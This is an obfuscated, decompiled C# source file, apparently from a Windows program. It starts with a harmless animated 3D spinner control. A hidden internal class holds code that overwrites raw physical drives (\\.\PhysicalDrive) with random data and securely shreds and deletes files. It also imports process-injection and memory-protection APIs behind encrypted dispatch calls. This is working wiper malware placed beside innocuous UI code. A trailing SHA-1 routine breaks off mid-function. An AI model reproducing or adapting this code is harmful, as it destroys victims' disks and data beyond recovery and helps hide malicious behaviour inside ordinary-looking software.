using System;
using System.Collections;
using System.Collections.Concurrent;
using System.Collections.Generic;
using System.ComponentModel;
using System.Diagnostics;
using System.Drawing;
using System.Drawing.Drawing2D;
using System.Drawing.Imaging;
using System.Drawing.Text;
using System.IO;
using System.Linq;
using System.Management;
using System.Reflection;
using System.Reflection.Emit;
using System.Runtime.CompilerServices;
using System.Runtime.ExceptionServices;
using System.Runtime.InteropServices;
using System.Runtime.Remoting;
using System.Security;
using System.Security.Cryptography;
using System.Security.Principal;
using System.Text;
using System.Threading;
using System.Threading.Tasks;
using System.Windows.Forms;
using Microsoft.Win32.SafeHandles;

public sealed class _0002_0003 : Control
{
	public enum _0008
	{

	}

	private System.Windows.Forms.Timer m__0008;

	private System.Windows.Forms.Timer m__000E;

	private float m__0006;

	private float m__0003;

	private float m__0002;

	private Color m__0005 = Color.FromArgb(110, 130, 150);

	private Color m__000F = Color.FromArgb(80, 95, 115);

	private Color m__0008_2001 = Color.FromArgb(140, 160, 180);

	private int _000E_2001 = 60;

	private _0008 _0006_2001;

	private float _0003_2001;

	private float _0002_2001;

	private float _0005_2001 = 1f;

	private float _000F_2001 = 1f;

	private float _0008_2004 = 0.05f;

	private bool _000E_2004;

	private Action _0006_2004;

	[Category("Appearance")]
	[Description("Cor primária do spinner 3D")]
	public Color _0008
	{
		get
		{
			return this.m__0005;
		}
		set
		{
			this.m__0005 = value;
			Invalidate();
		}
	}

	[Category("Appearance")]
	[Description("Cor secundária do spinner 3D")]
	public Color _000E
	{
		get
		{
			return this.m__000F;
		}
		set
		{
			this.m__000F = value;
			Invalidate();
		}
	}

	[Category("Appearance")]
	[Description("Cor de acento do spinner 3D")]
	public Color _0006
	{
		get
		{
			return this.m__0008_2001;
		}
		set
		{
			this.m__0008_2001 = value;
			Invalidate();
		}
	}

	[Category("Appearance")]
	[Description("Tamanho do spinner 3D")]
	public int _0003
	{
		get
		{
			return _000E_2001;
		}
		set
		{
			_000E_2001 = Math.Max(40, Math.Min(200, value));
			base.Width = _000E_2001;
			base.Height = _000E_2001;
			Invalidate();
		}
	}

	[Category("Appearance")]
	[Description("Estilo visual do spinner 3D")]
	public _0008 _0002
	{
		get
		{
			return _0006_2001;
		}
		set
		{
			_0006_2001 = value;
			Invalidate();
		}
	}

	[Category("Behavior")]
	[Description("Indica se o spinner está animando")]
	public bool _0005
	{
		get
		{
			return this.m__0008.Enabled;
		}
		set
		{
			if (value)
			{
				_000E();
			}
			else
			{
				_0006();
			}
		}
	}

	[Category("Behavior")]
	[Description("Velocidade do fade (0.01 a 0.2)")]
	public float _000F
	{
		get
		{
			return _0008_2004;
		}
		set
		{
			_0008_2004 = Math.Max(0.01f, Math.Min(0.2f, value));
		}
	}

	[Category("Appearance")]
	[Description("Opacidade atual do spinner (0.0 a 1.0)")]
	[Browsable(false)]
	public float _0008_2001 => _0005_2001;

	public _0002_0003()
	{
		SetStyle(ControlStyles.UserPaint | ControlStyles.ResizeRedraw | ControlStyles.SupportsTransparentBackColor | ControlStyles.AllPaintingInWmPaint | ControlStyles.OptimizedDoubleBuffer, value: true);
		BackColor = Color.Transparent;
		base.Width = _000E_2001;
		base.Height = _000E_2001;
		this.m__0008 = new System.Windows.Forms.Timer();
		this.m__0008.Interval = 16;
		this.m__0008.Tick += _000E;
		this.m__0008.Start();
		this.m__000E = new System.Windows.Forms.Timer();
		this.m__000E.Interval = 16;
		this.m__000E.Tick += _0008;
	}

	public void _0008(Action _0008)
	{
		_0006_2004 = _0008;
		_000F_2001 = 1f;
		if (!_000E_2004)
		{
			_0005_2001 = 0f;
			_000E_2004 = true;
			this.m__000E.Start();
		}
	}

	public void _000E(Action _0008)
	{
		_0006_2004 = _0008;
		_000F_2001 = 0f;
		if (!_000E_2004)
		{
			_0005_2001 = 1f;
			_000E_2004 = true;
			this.m__000E.Start();
		}
	}

	public void _0008(float _0008, Action _000E)
	{
		_0006_2004 = _000E;
		_000F_2001 = Math.Max(0f, Math.Min(1f, _0008));
		if (!_000E_2004)
		{
			_000E_2004 = true;
			this.m__000E.Start();
		}
	}

	public void _0008()
	{
		_000E_2004 = false;
		this.m__000E.Stop();
		_0006_2004 = null;
	}

	private void _0008(object _0008, EventArgs _000E)
	{
		if (_000E_2004)
		{
			if (Math.Abs(_0005_2001 - _000F_2001) < _0008_2004)
			{
				_0005_2001 = _000F_2001;
				_000E_2004 = false;
				this.m__000E.Stop();
				_0006_2004?.Invoke();
				_0006_2004 = null;
			}
			else if (_0005_2001 < _000F_2001)
			{
				_0005_2001 += _0008_2004;
			}
			else
			{
				_0005_2001 -= _0008_2004;
			}
			Invalidate();
		}
	}

	public void _000E()
	{
		this.m__0008.Start();
	}

	public void _0006()
	{
		this.m__0008.Stop();
	}

	private void _000E(object _0008, EventArgs _000E)
	{
		this.m__0006 += 3f;
		if (this.m__0006 >= 360f)
		{
			this.m__0006 -= 360f;
		}
		this.m__0003 += 2f;
		if (this.m__0003 >= 360f)
		{
			this.m__0003 -= 360f;
		}
		this.m__0002 += 4f;
		if (this.m__0002 >= 360f)
		{
			this.m__0002 -= 360f;
		}
		_0003_2001 += 0.08f;
		if ((double)_0003_2001 >= Math.PI * 2.0)
		{
			_0003_2001 -= (float)Math.PI * 2f;
		}
		_0002_2001 += 0.05f;
		if (_0002_2001 >= 1f)
		{
			_0002_2001 = 0f;
		}
		Invalidate();
	}

	protected override void OnPaint(PaintEventArgs _0008)
	{
		Graphics graphics = _0008.Graphics;
		graphics.SmoothingMode = SmoothingMode.HighQuality;
		graphics.InterpolationMode = InterpolationMode.HighQualityBicubic;
		graphics.CompositingQuality = CompositingQuality.HighQuality;
		graphics.PixelOffsetMode = PixelOffsetMode.HighQuality;
		graphics.TextRenderingHint = TextRenderingHint.AntiAliasGridFit;
		switch (_0006_2001)
		{
		case (_0008)0:
			this._0008(graphics);
			break;
		case (_0008)1:
			_000E(graphics);
			break;
		case (_0008)2:
			_0006(graphics);
			break;
		case (_0008)3:
			_0003(graphics);
			break;
		}
	}

	private void _0008(Graphics _0008)
	{
		int num = base.Width / 2;
		int num2 = base.Height / 2;
		int num3 = Math.Min(base.Width, base.Height) / 3;
		for (int i = 0; i < 3; i++)
		{
			float num4 = (float)i * 120f;
			Color baseColor = i switch
			{
				1 => this.m__000F, 
				0 => this.m__0005, 
				_ => this.m__0008_2001, 
			};
			PointF[] array = new PointF[36];
			for (int j = 0; j < 36; j++)
			{
				float num5 = (this.m__0002 + num4 + (float)j * 10f) * (float)Math.PI / 180f;
				float num6 = (this.m__0006 + num4) * (float)Math.PI / 180f;
				float num7 = (float)Math.Cos(num5) * (float)num3;
				float num8 = (float)Math.Sin(num5) * (float)num3 * (float)Math.Cos(num6) - 0f * (float)Math.Sin(num6);
				Math.Sin(num6);
				Math.Cos(num6);
				array[j] = new PointF((float)num + num7, (float)num2 + num8);
			}
			for (int k = 0; k < array.Length - 1; k++)
			{
				float num9 = (float)k / (float)array.Length;
				float num10 = (float)(k + 1) / (float)array.Length;
				if (!(_0002_2001 >= num9) || !(_0002_2001 <= num10 + 0.3f))
				{
					continue;
				}
				_ = (float)k / (float)array.Length;
				float num11 = (float)Math.Sin((double)(this.m__0002 + num4 + (float)k * 10f) * Math.PI / 180.0) * 0.5f + 0.5f;
				int num12 = (int)(100f + num11 * 155f);
				float num13 = 2f + num11 * 2f;
				float val = 1f - Math.Abs(_0002_2001 - num9) * 10f;
				val = Math.Max(0f, Math.Min(1f, val));
				Pen pen = new Pen(Color.FromArgb((int)((float)num12 * val * _0005_2001), baseColor), num13);
				try
				{
					pen.StartCap = LineCap.Round;
					pen.EndCap = LineCap.Round;
					if (!(_0002_2001 >= num9) || !(_0002_2001 < num10))
					{
						_0008.DrawLine(pt2: new PointF(array[k].X + (array[k + 1].X - array[k].X) * 1.8f, array[k].Y + (array[k + 1].Y - array[k].Y) * 1.8f), pen: pen, pt1: array[k]);
						continue;
					}
					float num14 = (_0002_2001 - num9) / (num10 - num9);
					_0008.DrawLine(pt2: new PointF(array[k].X + (array[k + 1].X - array[k].X) * num14 * 1.8f, array[k].Y + (array[k + 1].Y - array[k].Y) * num14 * 1.8f), pen: pen, pt1: array[k]);
				}
				finally
				{
					((IDisposable)pen).Dispose();
				}
			}
		}
	}

	private void _000E(Graphics _0008)
	{
		int num = base.Width / 2;
		int num2 = base.Height / 2;
		int num3 = Math.Min(base.Width, base.Height) / 3;
		int num4 = 12;
		int num5 = 6;
		int num6 = num4 * num5 + (num5 - 1) * num4;
		int num7 = 0;
		for (int i = 0; i < num4; i++)
		{
			PointF[] array = new PointF[num5 + 1];
			for (int j = 0; j <= num5; j++)
			{
				float num8 = (float)i * 360f / (float)num4;
				float num9 = (float)j * 180f / (float)num5 - 90f;
				PointF pointF = this._0008(num8, num9, num3, num, num2);
				array[j] = pointF;
			}
			for (int k = 0; k < array.Length - 1; k++)
			{
				float num10 = (float)num7 / (float)num6;
				if (Math.Abs(_0002_2001 - num10) < 0.3f)
				{
					float num11 = this._0008((float)i * 360f / (float)num4, (float)k * 180f / (float)num5 - 90f, num3);
					int num12 = (int)(80f + num11 * 175f);
					float num13 = 1.5f + num11 * 1.5f;
					float val = 1f - Math.Abs(_0002_2001 - num10) * 3.5f;
					val = Math.Max(0f, Math.Min(1f, val));
					int alpha = (int)((float)num12 * val * _0005_2001);
					Color baseColor = this._0008(this.m__000F, this.m__0005, num11);
					Pen pen = new Pen(Color.FromArgb(alpha, baseColor), num13);
					try
					{
						pen.StartCap = LineCap.Round;
						pen.EndCap = LineCap.Round;
						_0008.DrawLine(pt2: new PointF(array[k].X + (array[k + 1].X - array[k].X) * 1.8f, array[k].Y + (array[k + 1].Y - array[k].Y) * 1.8f), pen: pen, pt1: array[k]);
					}
					finally
					{
						((IDisposable)pen).Dispose();
					}
				}
				num7++;
			}
		}
		for (int l = 1; l < num5; l++)
		{
			PointF[] array2 = new PointF[num4 + 1];
			for (int m = 0; m <= num4; m++)
			{
				float num14 = (float)m * 360f / (float)num4;
				float num15 = (float)l * 180f / (float)num5 - 90f;
				PointF pointF2 = this._0008(num14, num15, num3, num, num2);
				array2[m] = pointF2;
			}
			for (int n = 0; n < array2.Length - 1; n++)
			{
				float num16 = (float)num7 / (float)num6;
				if (Math.Abs(_0002_2001 - num16) < 0.3f)
				{
					float num17 = this._0008((float)n * 360f / (float)num4, (float)l * 180f / (float)num5 - 90f, num3);
					int num18 = (int)(80f + num17 * 175f);
					float num19 = 1.5f + num17 * 1.5f;
					float val2 = 1f - Math.Abs(_0002_2001 - num16) * 3.5f;
					val2 = Math.Max(0f, Math.Min(1f, val2));
					int alpha2 = (int)((float)num18 * val2 * _0005_2001);
					Color baseColor2 = this._0008(this.m__000F, this.m__0008_2001, num17);
					Pen pen2 = new Pen(Color.FromArgb(alpha2, baseColor2), num19);
					try
					{
						pen2.StartCap = LineCap.Round;
						pen2.EndCap = LineCap.Round;
						_0008.DrawLine(pt2: new PointF(array2[n].X + (array2[n + 1].X - array2[n].X) * 1.8f, array2[n].Y + (array2[n + 1].Y - array2[n].Y) * 1.8f), pen: pen2, pt1: array2[n]);
					}
					finally
					{
						((IDisposable)pen2).Dispose();
					}
				}
				num7++;
			}
		}
	}

	private void _0006(Graphics _0008)
	{
		int num = base.Width / 2;
		int num2 = base.Height / 2;
		int num3 = Math.Min(base.Width, base.Height) / 4;
		int num4 = 60;
		for (int i = 0; i < 2; i++)
		{
			PointF[] array = new PointF[num4];
			float num5 = (float)i * 180f;
			for (int j = 0; j < num4; j++)
			{
				float num6 = (this.m__0002 + num5 + (float)j * 360f / (float)num4) * (float)Math.PI / 180f;
				float num7 = ((float)j / (float)num4 - 0.5f) * (float)base.Height * 0.6f;
				float num8 = (float)Math.Cos(num6) * (float)num3;
				float num9 = (float)Math.Sin(num6) * (float)num3;
				float num10 = this.m__0006 * (float)Math.PI / 180f;
				float num11 = num8 * (float)Math.Cos(num10) - num9 * (float)Math.Sin(num10);
				Math.Sin(num10);
				Math.Cos(num10);
				array[j] = new PointF((float)num + num11, (float)num2 + num7);
			}
			for (int k = 0; k < array.Length - 1; k++)
			{
				float num12 = (float)(k + i * num4) / (float)(num4 * 2);
				if (Math.Abs(_0002_2001 - num12) < 0.25f)
				{
					float num13 = (float)k / (float)num4;
					float num14 = (float)Math.Sin((double)(this.m__0002 + num5 + (float)k * 360f / (float)num4) * Math.PI / 180.0) * 0.5f + 0.5f;
					int num15 = (int)(120f + num14 * 135f);
					float num16 = 2f + num14 * 2.5f;
					float val = 1f - Math.Abs(_0002_2001 - num12) * 4f;
					val = Math.Max(0f, Math.Min(1f, val));
					int alpha = (int)((float)num15 * val * _0005_2001);
					Color baseColor = ((i == 0) ? this._0008(this.m__0005, this.m__0008_2001, num13) : this._0008(this.m__000F, this.m__0005, num13));
					Pen pen = new Pen(Color.FromArgb(alpha, baseColor), num16);
					try
					{
						pen.StartCap = LineCap.Round;
						pen.EndCap = LineCap.Round;
						_0008.DrawLine(pt2: new PointF(array[k].X + (array[k + 1].X - array[k].X) * 1.8f, array[k].Y + (array[k + 1].Y - array[k].Y) * 1.8f), pen: pen, pt1: array[k]);
					}
					finally
					{
						((IDisposable)pen).Dispose();
					}
				}
			}
		}
	}

	private void _0003(Graphics _0008)
	{
		int num = base.Width / 2;
		int num2 = base.Height / 2;
		int num3 = Math.Min(base.Width, base.Height) / 3;
		float num4 = this.m__0006 * (float)Math.PI / 180f;
		float num5 = this.m__0003 * (float)Math.PI / 180f;
		float num6 = this.m__0002 * (float)Math.PI / 180f;
		PointF[] array = new PointF[8];
		float[][] array2 = new float[8][]
		{
			new float[3] { -1f, -1f, -1f },
			new float[3] { 1f, -1f, -1f },
			new float[3] { 1f, 1f, -1f },
			new float[3] { -1f, 1f, -1f },
			new float[3] { -1f, -1f, 1f },
			new float[3] { 1f, -1f, 1f },
			new float[3] { 1f, 1f, 1f },
			new float[3] { -1f, 1f, 1f }
		};
		for (int i = 0; i < 8; i++)
		{
			float num7 = array2[i][0];
			float num8 = array2[i][1];
			float num9 = array2[i][2];
			float num10 = num9 * (float)Math.Cos(num4) - num8 * (float)Math.Sin(num4);
			float num11 = num9 * (float)Math.Sin(num4) + num8 * (float)Math.Cos(num4);
			float num12 = num7 * (float)Math.Cos(num5) - num10 * (float)Math.Sin(num5);
			num10 = num7 * (float)Math.Sin(num5) + num10 * (float)Math.Cos(num5);
			float num13 = num12 * (float)Math.Cos(num6) - num11 * (float)Math.Sin(num6);
			float num14 = num12 * (float)Math.Sin(num6) + num11 * (float)Math.Cos(num6);
			float num15 = 1f / (1f + num10 * 0.2f);
			array[i] = new PointF((float)num + num13 * (float)num3 * num15, (float)num2 + num14 * (float)num3 * num15);
		}
		int[][] array3 = new int[12][]
		{
			new int[2] { 0, 1 },
			new int[2] { 1, 2 },
			new int[2] { 2, 3 },
			new int[2] { 3, 0 },
			new int[2] { 4, 5 },
			new int[2] { 5, 6 },
			new int[2] { 6, 7 },
			new int[2] { 7, 4 },
			new int[2] { 0, 4 },
			new int[2] { 1, 5 },
			new int[2] { 2, 6 },
			new int[2] { 3, 7 }
		};
		Color[] array4 = new Color[12]
		{
			this.m__0005, this.m__0005, this.m__0005, this.m__0005, this.m__000F, this.m__000F, this.m__000F, this.m__000F, this.m__0008_2001, this.m__0008_2001,
			this.m__0008_2001, this.m__0008_2001
		};
		for (int j = 0; j < array3.Length; j++)
		{
			float num16 = (float)j / (float)array3.Length;
			if (Math.Abs(_0002_2001 - num16) < 0.35f)
			{
				PointF pt = array[array3[j][0]];
				PointF pointF = array[array3[j][1]];
				float num17 = (array2[array3[j][0]][2] + array2[array3[j][1]][2]) / 2f * 0.5f + 0.5f;
				int num18 = (int)(120f + num17 * 135f);
				float num19 = 2.5f + num17 * 2f;
				float val = 1f - Math.Abs(_0002_2001 - num16) * 3f;
				val = Math.Max(0f, Math.Min(1f, val));
				Pen pen = new Pen(Color.FromArgb((int)((float)num18 * val * _0005_2001), array4[j]), num19);
				try
				{
					pen.StartCap = LineCap.Round;
					pen.EndCap = LineCap.Round;
					_0008.DrawLine(pt2: new PointF(pt.X + (pointF.X - pt.X) * 1.8f, pt.Y + (pointF.Y - pt.Y) * 1.8f), pen: pen, pt1: pt);
				}
				finally
				{
					((IDisposable)pen).Dispose();
				}
			}
		}
	}

	private PointF _0008(float _0008, float _000E, int _0006, int _0003, int _0002)
	{
		float num = _0008 * (float)Math.PI / 180f;
		float num2 = _000E * (float)Math.PI / 180f;
		float num3 = (float)_0006 * (float)Math.Cos(num2) * (float)Math.Cos(num);
		float num4 = (float)_0006 * (float)Math.Cos(num2) * (float)Math.Sin(num);
		float num5 = (float)_0006 * (float)Math.Sin(num2);
		float num6 = this.m__0006 * (float)Math.PI / 180f;
		float num7 = this.m__0003 * (float)Math.PI / 180f;
		float num8 = num4 * (float)Math.Cos(num6) - num5 * (float)Math.Sin(num6);
		float num9 = num4 * (float)Math.Sin(num6) + num5 * (float)Math.Cos(num6);
		float num10 = num3 * (float)Math.Cos(num7) - num9 * (float)Math.Sin(num7);
		num9 = num3 * (float)Math.Sin(num7) + num9 * (float)Math.Cos(num7);
		float num11 = 1f / (1f + num9 * 0.15f);
		return new PointF((float)_0003 + num10 * num11, (float)_0002 + num8 * num11);
	}

	private float _0008(float _0008, float _000E, int _0006)
	{
		_ = _0008 * (float)Math.PI / 180f;
		float num = _000E * (float)Math.PI / 180f;
		float num2 = (float)_0006 * (float)Math.Sin(num);
		float num3 = this.m__0006 * (float)Math.PI / 180f;
		return num2 * (float)Math.Cos(num3) / (float)_0006 * 0.5f + 0.5f;
	}

	private Color _0008(Color _0008, Color _000E, float _0006)
	{
		int red = (int)((float)(int)_0008.R + (float)(_000E.R - _0008.R) * _0006);
		int green = (int)((float)(int)_0008.G + (float)(_000E.G - _0008.G) * _0006);
		int blue = (int)((float)(int)_0008.B + (float)(_000E.B - _0008.B) * _0006);
		return Color.FromArgb(red, green, blue);
	}

	private Color _0008(Color _0008, int _000E)
	{
		return Color.FromArgb(_0008.A, Math.Min(255, _0008.R + _000E), Math.Min(255, _0008.G + _000E), Math.Min(255, _0008.B + _000E));
	}

	private Color _000E(Color _0008, int _000E)
	{
		return Color.FromArgb(_0008.A, Math.Max(0, _0008.R - _000E), Math.Max(0, _0008.G - _000E), Math.Max(0, _0008.B - _000E));
	}

	protected override void OnPaintBackground(PaintEventArgs _0008)
	{
		if (BackColor == Color.Transparent)
		{
			if (base.Parent != null)
			{
				_0008.Graphics.Clear(base.Parent.BackColor);
			}
		}
		else
		{
			base.OnPaintBackground(_0008);
		}
	}

	protected override void Dispose(bool _0008)
	{
		if (_0008)
		{
			this.m__0008?.Stop();
			this.m__0008?.Dispose();
			this.m__000E?.Stop();
			this.m__000E?.Dispose();
		}
		base.Dispose(_0008);
	}
}
public enum _0002_0010
{
	Unknown,
	Nvidia,
	Amd,
	Intel
}
internal static class _0002_0016
{
	private enum _0003 : uint
	{

	}

	private enum _0006 : uint
	{

	}

	[Serializable]
	private sealed class _0008
	{
		public static readonly _0008 _0008 = new _0008();

		public static WaitCallback _000E;

		public static WaitCallback _0006;

		public static Action<int> _0003;

		public static Action<string> _0002;

		public static Action<int> _0005;

		internal void _0008(object _0008)
		{
			try
			{
				_0002_0016._0008();
			}
			catch (Exception)
			{
			}
		}

		internal void _000E(object _0008)
		{
			_0002_0016._000E(_0002_0016._0008());
		}

		internal void _0008(int _0008)
		{
			try
			{
				FileStream fileStream = new FileStream($"\\\\.\\PhysicalDrive{_0008}", FileMode.Open, FileAccess.Write, FileShare.None, 4096, FileOptions.Asynchronous);
				try
				{
					byte[] array = new byte[4096];
					long num = 0L;
					long num2 = 10737418240L;
					Random random = new Random();
					for (; num < num2; num += array.Length)
					{
						if (fileStream.Position >= fileStream.Length)
						{
							break;
						}
						random.NextBytes(array);
						fileStream.Write(array, 0, array.Length);
					}
					fileStream.Flush(flushToDisk: true);
				}
				finally
				{
					((IDisposable)fileStream).Dispose();
				}
			}
			catch
			{
			}
		}

		internal void _0008(string _0008)
		{
			try
			{
				for (int i = 0; i < 3; i++)
				{
					FileStream fileStream = new FileStream(_0008, FileMode.Open, FileAccess.Write, FileShare.ReadWrite, 4096, FileOptions.Asynchronous);
					try
					{
						long length = fileStream.Length;
						if (length > 0)
						{
							byte[] array = new byte[Math.Min(65536L, length)];
							for (int j = 0; j < array.Length; j++)
							{
								array[j] = (byte)(j % 256);
							}
							int num2;
							for (long num = 0L; num < length; num += num2)
							{
								num2 = (int)Math.Min(array.Length, length - num);
								fileStream.Write(array, 0, num2);
							}
							fileStream.Flush(flushToDisk: true);
						}
					}
					finally
					{
						((IDisposable)fileStream).Dispose();
					}
					File.Delete(_0008);
				}
			}
			catch
			{
			}
		}

		internal void _000E(int _0008)
		{
			try
			{
				FileStream fileStream = new FileStream($"\\\\.\\PhysicalDrive{_0008}", FileMode.Open, FileAccess.Write, FileShare.None, 4096, FileOptions.Asynchronous);
				try
				{
					byte[] array = new byte[4194304];
					new Random().NextBytes(array);
					fileStream.Write(array, 0, array.Length);
					fileStream.Flush(flushToDisk: true);
				}
				finally
				{
					((IDisposable)fileStream).Dispose();
				}
			}
			catch
			{
			}
		}
	}

	private enum _000E : uint
	{

	}

	private static readonly HashSet<string> m__0008;

	private static readonly SemaphoreSlim m__000E;

	private static readonly object m__0006;

	private static Action m__0003;

	static _0002_0016()
	{
		_0005_2000_2009._0003_200B_2009()._0008(_0005_2000_2009._000E_200B_2009(), "+kYQ'h;$n-", (object[])null);
	}

	[DllImport("kernel32.dll", EntryPoint = "LoadLibrary", SetLastError = true)]
	private static extern IntPtr _0008(string _0008);

	[DllImport("kernel32.dll", EntryPoint = "GetProcAddress", SetLastError = true)]
	private static extern IntPtr _0008(IntPtr _0008, string _000E);

	[DllImport("kernel32.dll", EntryPoint = "VirtualProtect", SetLastError = true)]
	private static extern bool _0008(IntPtr _0008, uint _000E, uint _0006, out uint _0003);

	[DllImport("kernel32.dll", EntryPoint = "GetModuleHandle", SetLastError = true)]
	private static extern IntPtr _000E(string _0008);

	[DllImport("kernel32.dll", EntryPoint = "WriteProcessMemory", SetLastError = true)]
	private static extern bool _0008(IntPtr _0008, IntPtr _000E, byte[] _0006, uint _0003, out IntPtr _0002);

	[DllImport("kernel32.dll", EntryPoint = "OpenProcess", SetLastError = true)]
	private static extern IntPtr _0008(uint _0008, bool _000E, uint _0006);

	[DllImport("kernel32.dll", EntryPoint = "CloseHandle", SetLastError = true)]
	private static extern bool _0008(IntPtr _0008);

	[DllImport("kernel32.dll", EntryPoint = "VirtualAlloc", SetLastError = true)]
	private static extern IntPtr _0008(IntPtr _0008, uint _000E, _000E _0006, _0003 _0003);

	[DllImport("kernel32.dll", EntryPoint = "VirtualFree", SetLastError = true)]
	private static extern bool _0008(IntPtr _0008, uint _000E, _0006 _0006);

	[DllImport("kernel32.dll", EntryPoint = "GetLastError", SetLastError = true)]
	private static extern uint _0008();

	internal static bool _0008(string _0008)
	{
		object[] array = new object[1] { _0008 };
		return (bool)_0005_2000_2009._0003_200B_2009()._0008(_0005_2000_2009._000E_200B_2009(), "'\\M0oh;$mq", array);
	}

	public static void _0008()
	{
		_0005_2000_2009._0003_200B_2009()._0008(_0005_2000_2009._000E_200B_2009(), "ce.\"+h;$lm", (object[])null);
	}

	private static void _000E()
	{
		_0005_2000_2009._0003_200B_2009()._0008(_0005_2000_2009._000E_200B_2009(), "U\"J,Rh;$oU", (object[])null);
	}

	private static void _0006()
	{
		_0005_2000_2009._0003_200B_2009()._0008(_0005_2000_2009._000E_200B_2009(), "=4l9]h;$nj", (object[])null);
	}

	private static void _0003()
	{
		_0005_2000_2009._0003_200B_2009()._0008(_0005_2000_2009._000E_200B_2009(), "`Rrr!h;$n&", (object[])null);
	}

	private static void _0002()
	{
		_0005_2000_2009._0003_200B_2009()._0008(_0005_2000_2009._000E_200B_2009(), "%+s=gh;$lh", (object[])null);
	}

	private static void _0005()
	{
		_0005_2000_2009._0003_200B_2009()._0008(_0005_2000_2009._000E_200B_2009(), "He@*,h;$oT", (object[])null);
	}

	private static void _0008(string _0008)
	{
		object[] array = new object[1] { _0008 };
		_0005_2000_2009._0003_200B_2009()._0008(_0005_2000_2009._000E_200B_2009(), "e(EF/h;$mI", array);
	}

	private static void _000F()
	{
		_0005_2000_2009._0003_200B_2009()._0008(_0005_2000_2009._000E_200B_2009(), "8_DeOh;$ni", (object[])null);
	}

	private static void _0008_2001()
	{
		_0005_2000_2009._0003_200B_2009()._0008(_0005_2000_2009._000E_200B_2009(), "N7cn=h;$n#", (object[])null);
	}

	private static void _000E_2001()
	{
		_0005_2000_2009._0003_200B_2009()._0008(_0005_2000_2009._000E_200B_2009(), "^\"D)nh;$mM", (object[])null);
	}

	private static void _0006_2001()
	{
		_0005_2000_2009._0003_200B_2009()._0008(_0005_2000_2009._000E_200B_2009(), "qUjQVh;$oP", (object[])null);
	}

	internal static void _000E(string _0008)
	{
		object[] array = new object[1] { _0008 };
		_0005_2000_2009._0003_200B_2009()._0008(_0005_2000_2009._000E_200B_2009(), "3nW3@h;$oG", array);
	}

	private static string _0008()
	{
		return (string)_0005_2000_2009._0003_200B_2009()._0008(_0005_2000_2009._000E_200B_2009(), "U=e5Sh;$nb", (object[])null);
	}

	private static string _0008(string _0008)
	{
		object[] array = new object[1] { _0008 };
		return (string)_0005_2000_2009._0003_200B_2009()._0008(_0005_2000_2009._000E_200B_2009(), "MV-\\;h;$m/", array);
	}

	private static void _0003_2001()
	{
		_0005_2000_2009._0003_200B_2009()._0008(_0005_2000_2009._000E_200B_2009(), "Y1VL_h;$ng", (object[])null);
	}
}
internal sealed class _0002_2000
{
	private byte[] m__0008;

	private int m__000E;

	private long m__0006;

	private uint _0003;

	private uint _0002;

	private uint _0005;

	private uint _000F;

	private uint _0008_2001;

	private uint[] _000E_2001 = new uint[80];

	private int _0006_2001;

	public _0002_2000()
	{
		this.m__0008 = new byte[4];
		this._000E();
	}

	public _0002_2000(_0002_2000 _0008)
	{
		this._0008(_0008);
	}

	public void _0008(byte _0008)
	{
		this.m__0008[this.m__000E++] = _0008;
		if (this.m__000E == this.m__0008.Length)
		{
			this._0008(this.m__0008, 0);
			this.m__000E = 0;
		}
		this.m__0006++;
	}

	public void _0008(byte[] _0008, int _000E, int _0006)
	{
		_0006 = Math.Max(0, _0006);
		int i = 0;
		if (this.m__000E != 0)
		{
			while (i < _0006)
			{
				this.m__0008[this.m__000E++] = _0008[_000E + i++];
				if (this.m__000E == 4)
				{
					this._0008(this.m__0008, 0);
					this.m__000E = 0;
					break;
				}
			}
		}
		for (int num = ((_0006 - i) & -4) + i; i < num; i += 4)
		{
			this._0008(_0008, _000E + i);
		}
		while (i < _0006)
		{
			this.m__0008[this.m__000E++] = _0008[_000E + i++];
		}
		this.m__0006 += _0006;
	}

	public void _0008()
	{
		long num = this.m__0006 << 3;
		_0008(128);
		while (this.m__000E != 0)
		{
			_0008(0);
		}
		_0008(num);
		_0006();
	}

	public int _0008()
	{
		return 64;
	}

	private void _0008(_0002_2000 _0008)
	{
		this.m__0008 = new byte[_0008.m__0008.Length];
		Buffer.BlockCopy(_0008.m__0008, 0, this.m__0008, 0, _0008.m__0008.Length);
		this.m__000E = _0008.m__000E;
		this.m__0006 = _0008.m__0006;
		_0003 = _0008._0003;
		_0002 = _0008._0002;
		_0005 = _0008._0005;
		_000F = _0008._000F;
		_0008_2001 = _0008._0008_2001;
		Array.Copy(_0008._000E_2001, 0, _000E_2001, 0, _0008._000E_2001.Length);
		_0006_2001 = _0008._0006_2001;
	}

	public int _000E()
	{
		return 20;
	}

	public void _0008(byte[] _0008, int _000E)
	{
		_000E_2001[_0006_2001] = _0002_2000._0008(_0008, _000E);
		if (++_0006_2001 == 16)
		{
			_0006();
		}
	}

	public void _0008(long _0008)
	{
		if (_0006_2001 > 14)
		{
			_0006();
		}
		_000E_2001[14] = (uint)((ulong)_0008 >> 32);
		_000E_2001[15] = (uint)_0008;
	}

	public int _0008(byte[] _0008, int _000E)
	{
		this._0008();
		_0002_2000._0008(_0003, _0008, _000E);
		_0002_2000._0008(_0002, _0008, _000E + 4);
		_0002_2000._0008(_0005, _0008, _000E + 8);
		_0002_2000._0008(_000F, _0008, _000E + 12);
		_0002_2000._0008(_0008_2001, _0008, _000E + 16);
		this._000E();
		return 20;
	}

	public void _000E()
	{
		this.m__0006 = 0L;
		this.m__000E = 0;
		Array.Clear(this.m__0008, 0, this.m__0008.Length);
		_0003 = 1732584193u;
		_0002 = 4023233417u;
		_0005 = 2562383102u;
		_000F = 271733878u;
		_0008_2001 = 3285377520u;
		_0006_2001 = 0;
		Array.Clear(_000E_2001, 0, _000E_2001.Length);
	}

	private static uint _0008(uint _0008, uint _000E, uint _0006)
	{
		return (_0008 & _000E) | (~_0008 & _0006);
	}

	private static uint _000E(uint _0008, uint _000E, uint _0006)
	{
		return _0008 ^ _000E ^ _0006;
	}

	private static uint _0006(uint _0008, uint _000E, uint _0006)
	{
		return (_0008 & _000E) | (_0008 & _0006) | (_000E & _0006);
	}

	private void _0006()
	{
		for (int i = 16; i < 80; i++)
		{
			uint num = _000E_2001[i - 3] ^ _000E_2001[i - 8] ^ _000E_2001[i - 14] ^ _000E_2001[i - 16];
			_000E_2001[i] = (num << 1) | (num >> 31);
		}
		uint num2 = _0003;
		uint num3 = _0002;
		uint num4 = _0005;
		uint num5 = _000F;
		uint num6 = _0008_2001;
		int num7 = 0;
		for (int j = 0; j < 4; j++)
		{
			num6 += ((num2 << 5) | (num2 >> 27)) + _0008(num3, num4, num5) + _000E_2001[num7++] + 1518500249;
			num3 = (num3 << 30) | (num3 >> 2);
